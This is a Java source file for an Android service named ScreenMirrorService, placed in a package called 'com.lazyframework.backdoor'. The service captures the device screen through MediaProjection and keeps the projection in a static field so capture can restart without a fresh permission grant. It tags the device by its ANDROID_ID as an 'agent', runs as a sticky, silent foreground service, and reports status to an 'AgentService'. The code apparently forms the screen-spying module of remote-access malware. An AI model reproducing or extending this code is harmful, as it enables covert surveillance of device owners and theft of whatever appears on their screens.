package com.lazyframework.backdoor;

import static android.app.Activity.RESULT_OK;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;

import androidx.annotation.RequiresApi;

@RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
public class ScreenMirrorService extends Service {

    private static final String TAG = "ScreenMirrorService";
    private static final String CHANNEL_ID = "screen_mirror_channel";
    private static final int NOTIFICATION_ID = 2;

    private MediaProjectionManager projectionManager;
    private MediaProjection mediaProjection;
    private ScreenMirrorHelper mirrorHelper;
    private Handler handler;
    private static boolean sIsMirroring = false;
    private static MediaProjection sMediaProjection = null;
    private String agentId = null;
    private boolean isServiceRunning = false;

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "🎬 ScreenMirrorService onCreate");

        projectionManager = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        handler = new Handler(Looper.getMainLooper());

        createNotificationChannel();

        // Initialize mirror helper
        mirrorHelper = new ScreenMirrorHelper();
        mirrorHelper.onCreate(this);

        // Set AgentService reference
        ScreenMirrorHelper.setAgentService(null); // Will be set from AgentService

        Log.d(TAG, "✅ ScreenMirrorService initialized");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "📡 onStartCommand");

        if (intent == null) {
            Log.w(TAG, "⚠️ Intent is null, stopping service");
            stopSelf();
            return START_NOT_STICKY;
        }

        String action = intent.getStringExtra("action");
        Log.d(TAG, "Action: " + action);

        // Get agent ID
        agentId = intent.getStringExtra("agent_id");
        if (agentId == null) {
            agentId = android.provider.Settings.Secure.getString(
                    getContentResolver(),
                    android.provider.Settings.Secure.ANDROID_ID
            );
        }

        if ("START_MIRROR".equals(action)) {
            int resultCode = intent.getIntExtra("media_projection_result", 0);
            Intent data = intent.getParcelableExtra("media_projection_data");
            handleStartMirror(resultCode, data);

        } else if ("START_MIRROR_ALTERNATIVE".equals(action)) {
            // Alternative start without permission result (for testing)
            handleAlternativeStart();

        } else if ("STOP_MIRROR".equals(action)) {
            handleStopMirror();

        } else if ("PAUSE_MIRROR".equals(action)) {
            handlePauseMirror();

        } else if ("RESUME_MIRROR".equals(action)) {
            handleResumeMirror();

        } else if ("GET_STATUS".equals(action)) {
            handleGetStatus();

        } else {
            Log.w(TAG, "⚠️ Unknown action: " + action);
        }

        return START_STICKY;
    }

    // ==================== HANDLE START MIRROR ====================

    private void handleStartMirror(int resultCode, Intent data) {
        Log.d(TAG, "handleStartMirror - resultCode: " + resultCode);

        if (resultCode == RESULT_OK && data != null) {
            try {
                // Get MediaProjection from result
                mediaProjection = projectionManager.getMediaProjection(resultCode, data);

                if (mediaProjection == null) {
                    Log.e(TAG, "❌ MediaProjection is null");
                    notifyMirrorError("Failed to get MediaProjection");
                    stopSelf();
                    return;
                }

                // Store static reference
                sMediaProjection = mediaProjection;

                // Start foreground service
                try {
                    startForegroundService();
                } catch (Exception e) {
                    Log.e(TAG, "Foreground error: " + e.getMessage());
                }

                // Start screen capture after a short delay
                handler.postDelayed(() -> {
                    if (mirrorHelper != null && mediaProjection != null) {
                        mirrorHelper.startScreenCapture(mediaProjection);
                        sIsMirroring = true;
                        isServiceRunning = true;
                        Log.d(TAG, "✅ Screen mirroring STARTED successfully");

                        // Update notification
                        updateNotification("Screen Mirror Active");

                        // Notify AgentService
                        notifyMirrorStarted();
                    } else {
                        Log.e(TAG, "❌ Mirror helper or projection is null");
                        notifyMirrorError("Mirror helper not ready");
                        stopSelf();
                    }
                }, 500);

            } catch (Exception e) {
                Log.e(TAG, "❌ Error starting mirror: " + e.getMessage(), e);
                notifyMirrorError("Error: " + e.getMessage());
                stopSelf();
            }
        } else {
            Log.w(TAG, "❌ User denied screen recording permission (resultCode: " + resultCode + ")");
            notifyMirrorError("Permission denied by user");
            stopSelf();
        }
    }

    private void handleAlternativeStart() {
        Log.d(TAG, "🔄 Alternative start - trying without MediaProjection");

        try {
            // Try to get existing MediaProjection
            if (sMediaProjection != null) {
                mediaProjection = sMediaProjection;
                startForegroundService();

                handler.postDelayed(() -> {
                    if (mirrorHelper != null) {
                        mirrorHelper.startScreenCapture(mediaProjection);
                        sIsMirroring = true;
                        isServiceRunning = true;
                        Log.d(TAG, "✅ Mirror started from existing projection");
                    }
                }, 300);
            } else {
                Log.e(TAG, "❌ No existing MediaProjection found");
                notifyMirrorError("No MediaProjection available");
                stopSelf();
            }
        } catch (Exception e) {
            Log.e(TAG, "❌ Alternative start failed: " + e.getMessage());
            notifyMirrorError("Alternative start failed");
            stopSelf();
        }
    }

    // ==================== HANDLE STOP MIRROR ====================

    private void handleStopMirror() {
        Log.d(TAG, "⏹️ Stopping mirror");

        sIsMirroring = false;
        isServiceRunning = false;

        if (mirrorHelper != null) {
            mirrorHelper.stopScreenCapture();
        }

        if (mediaProjection != null) {
            try {
                mediaProjection.stop();
                mediaProjection = null;
                sMediaProjection = null;
            } catch (Exception e) {
                Log.e(TAG, "Error stopping projection: " + e.getMessage());
            }
        }

        notifyMirrorStopped();
        stopSelf();
    }

    // ==================== HANDLE PAUSE/RESUME ====================

    private void handlePauseMirror() {
        if (mirrorHelper != null) {
            mirrorHelper.pauseCapture();
            Log.d(TAG, "⏸️ Mirror paused");
            updateNotification("Screen Mirror Paused");
        }
    }

    private void handleResumeMirror() {
        if (mirrorHelper != null) {
            mirrorHelper.resumeCapture();
            Log.d(TAG, "▶️ Mirror resumed");
            updateNotification("Screen Mirror Active");
        }
    }

    // ==================== HANDLE GET STATUS ====================

    private void handleGetStatus() {
        try {
            android.content.Intent statusIntent = new android.content.Intent(
                    "com.lazyframework.MIRROR_STATUS"
            );
            statusIntent.putExtra("is_mirroring", sIsMirroring);
            statusIntent.putExtra("is_capturing", mirrorHelper != null && mirrorHelper.isCapturing());
            statusIntent.putExtra("frame_count", mirrorHelper != null ? mirrorHelper.getFrameCount() : 0);
            sendBroadcast(statusIntent);
        } catch (Exception e) {
            Log.e(TAG, "Status broadcast error: " + e.getMessage());
        }
    }

    // ==================== FOREGROUND SERVICE ====================

    private void startForegroundService() {
        try {
            Notification notification = createNotification("Screen Mirror Active");

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                // Android 14+
                startForeground(NOTIFICATION_ID, notification,
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                // Android 10+
                startForeground(NOTIFICATION_ID, notification,
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else {
                startForeground(NOTIFICATION_ID, notification);
            }
            Log.d(TAG, "✅ Foreground service started");
        } catch (Exception e) {
            Log.e(TAG, "❌ Foreground error: " + e.getMessage());
        }
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Screen Mirror",
                    NotificationManager.IMPORTANCE_LOW
            );
            channel.setDescription("Screen Mirror Service");
            channel.setSound(null, null); // Silent

            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    private Notification createNotification(String text) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            return new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("📸 Screen Mirror")
                    .setContentText(text)
                    .setSmallIcon(android.R.drawable.ic_menu_camera)
                    .setPriority(Notification.PRIORITY_LOW)
                    .setOngoing(true)
                    .build();
        } else {
            return new Notification.Builder(this)
                    .setContentTitle("📸 Screen Mirror")
                    .setContentText(text)
                    .setSmallIcon(android.R.drawable.ic_menu_camera)
                    .setPriority(Notification.PRIORITY_LOW)
                    .setOngoing(true)
                    .build();
        }
    }

    private void updateNotification(String text) {
        try {
            startForeground(NOTIFICATION_ID, createNotification(text));
        } catch (Exception e) {
            Log.e(TAG, "Update notification error: " + e.getMessage());
        }
    }

    // ==================== NOTIFY AGENT SERVICE ====================

    private void notifyMirrorStarted() {
        try {
            Intent intent = new Intent("com.lazyframework.MIRROR_STARTED");
            intent.putExtra("agent_id", agentId);
            intent.putExtra("success", true);
            sendBroadcast(intent);
            Log.d(TAG, "📡 Mirror started broadcast sent");
        } catch (Exception e) {
            Log.e(TAG, "Broadcast error: " + e.getMessage());
        }
    }

    private void notifyMirrorStopped() {
        try {
            Intent intent = new Intent("com.lazyframework.MIRROR_STOPPED");
            intent.putExtra("agent_id", agentId);
            sendBroadcast(intent);
            Log.d(TAG, "📡 Mirror stopped broadcast sent");
        } catch (Exception e) {
            Log.e(TAG, "Broadcast error: " + e.getMessage());
        }
    }

    private void notifyMirrorError(String error) {
        try {
            Intent intent = new Intent("com.lazyframework.MIRROR_ERROR");
            intent.putExtra("agent_id", agentId);
            intent.putExtra("error", error);
            sendBroadcast(intent);
            Log.d(TAG, "📡 Mirror error broadcast sent: " + error);
        } catch (Exception e) {
            Log.e(TAG, "Broadcast error: " + e.getMessage());
        }
    }

    // ==================== STATIC METHODS ====================

    public static boolean isMirroring() {
        return sIsMirroring;
    }

    public static MediaProjection getMediaProjection() {
        return sMediaProjection;
    }

    // ==================== LIFECYCLE ====================

    @Override
    public void onDestroy() {
        super.onDestroy();

        Log.d(TAG, "⏹️ ScreenMirrorService onDestroy");

        sIsMirroring = false;
        isServiceRunning = false;

        if (mirrorHelper != null) {
            mirrorHelper.stopScreenCapture();
            mirrorHelper.destroy();
            mirrorHelper = null;
        }

        if (mediaProjection != null) {
            try {
                mediaProjection.stop();
            } catch (Exception e) {
                Log.e(TAG, "Error stopping projection: " + e.getMessage());
            }
            mediaProjection = null;
            sMediaProjection = null;
        }

        Log.d(TAG, "✅ ScreenMirrorService destroyed");
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}